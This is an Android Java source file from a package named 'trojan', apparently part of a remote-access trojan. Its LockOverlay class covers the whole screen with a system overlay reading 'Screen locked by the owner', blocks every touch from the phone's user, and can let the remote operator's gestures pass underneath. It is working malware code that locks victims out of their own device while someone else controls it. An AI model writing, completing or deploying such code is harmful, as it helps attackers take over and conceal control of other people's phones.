package com.remoto.trojan;

import android.content.Context;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.FrameLayout;
import android.widget.TextView;

/** Ecrã de bloqueio: cobre o ecrã e apanha todos os toques da pessoa. */
public class LockOverlay {
    public static volatile boolean locked = false;
    private static View view = null;
    private static WindowManager wm = null;
    private static WindowManager.LayoutParams lp = null;

    public static boolean isLocked() {
        return locked;
    }

    public static boolean show(final Context ctx) {
        if (view != null) {
            locked = true;
            return true;
        }
        final Object mon = new Object();
        Handler h = new Handler(Looper.getMainLooper());
        h.post(new Runnable() {
            public void run() {
                try {
                    wm = (WindowManager) ctx.getSystemService(Context.WINDOW_SERVICE);
                    FrameLayout root = new FrameLayout(ctx);
                    root.setBackgroundColor(0x66000000);
                    TextView tv = new TextView(ctx);
                    tv.setText("\uD83D\uDD12 Ecrã bloqueado\npelo dono");
                    tv.setTextColor(0xFFFFFFFF);
                    tv.setTextSize(22);
                    tv.setGravity(Gravity.CENTER);
                    root.addView(tv, new FrameLayout.LayoutParams(
                            FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT));
                    root.setOnTouchListener(new View.OnTouchListener() {
                        public boolean onTouch(View v, MotionEvent e) {
                            return true;
                        }
                    });
                    lp = new WindowManager.LayoutParams(
                            WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT,
                            Build.VERSION.SDK_INT >= 26 ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                                    : WindowManager.LayoutParams.TYPE_PHONE,
                            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                                    | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
                                    | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                            PixelFormat.TRANSLUCENT);
                    lp.gravity = Gravity.TOP | Gravity.LEFT;
                    wm.addView(root, lp);
                    view = root;
                    locked = true;
                } catch (Throwable t) {
                    view = null;
                }
                synchronized (mon) {
                    mon.notifyAll();
                }
            }
        });
        synchronized (mon) {
            if (view == null) {
                try {
                    mon.wait(1500);
                } catch (Exception e) {
                }
            }
        }
        locked = (view != null);
        return locked;
    }

    /** Deixa os gestos do dono passar por baixo do ecrã de bloqueio. */
    public static void setTouchable(final boolean touchable) {
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                if (view == null || wm == null || lp == null) return;
                if (touchable) lp.flags &= ~WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE;
                else lp.flags |= WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE;
                try {
                    wm.updateViewLayout(view, lp);
                } catch (Throwable t) {
                }
            }
        });
    }

    public static void hide(final Context ctx) {
        locked = false;
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    if (view != null && wm != null) wm.removeView(view);
                } catch (Throwable t) {
                }
                view = null;
            }
        });
    }
}
